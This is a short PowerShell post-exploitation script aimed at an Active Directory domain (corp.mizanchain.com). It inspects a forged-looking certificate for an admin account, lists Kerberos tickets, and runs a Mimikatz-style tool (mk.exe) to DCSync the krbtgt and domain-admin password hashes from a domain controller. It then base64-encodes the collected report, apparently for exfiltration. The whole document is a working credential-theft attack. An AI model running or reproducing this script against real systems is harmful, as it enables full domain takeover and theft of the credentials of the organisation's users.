$ErrorActionPreference='Continue'
$r=@()
$r+="=== SAN"
$r+=(& certutil -dump C:\Temp\ad.pem 2>&1 | Select-String -Pattern 'Subject:|UPN|Template|NotAfter|adm\.r\.cruz|Key Usages' | % { $_.Line })
$r+="=== PEMHK "+(Get-FileHash C:\Temp\ad.pem -Algorithm SHA256).Hash
$r+="=== KLIST_ADM"
$r+=(klist 2>&1 | Select-String -Pattern 'adm\.r\.cruz|krbtgt' | % { $_.Line })
$r+="=== DCSYNC_KRBTGT"
$r+=(& C:\Temp\mk.exe "privilege::debug" "lsadump::dcsync /domain:corp.mizanchain.com /dc:dc01.corp.mizanchain.com /user:krbtgt /authticket:C:\Temp\ad.kirbi" "exit" 2>&1 | Select-String -Pattern 'SAM Username|Object RID|Object Security|NTLM|SHA1|aes256_hmac|Credentials|Kerberos|Using|error|ERROR' | % { $_.Line })
$r+="=== DCSYNC_DA"
$r+=(& C:\Temp\mk.exe "privilege::debug" "lsadump::dcsync /domain:corp.mizanchain.com /dc:dc01.corp.mizanchain.com /user:adm.r.cruz /authticket:C:\Temp\ad.kirbi" "exit" 2>&1 | Select-String -Pattern 'SAM Username|Object RID|NTLM|SHA1|aes256_hmac' | % { $_.Line })
$r | Out-File -Encoding utf8 C:\Temp\rep.txt
"REPLEN " + (Get-Item C:\Temp\rep.txt).Length
[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Temp\rep.txt'))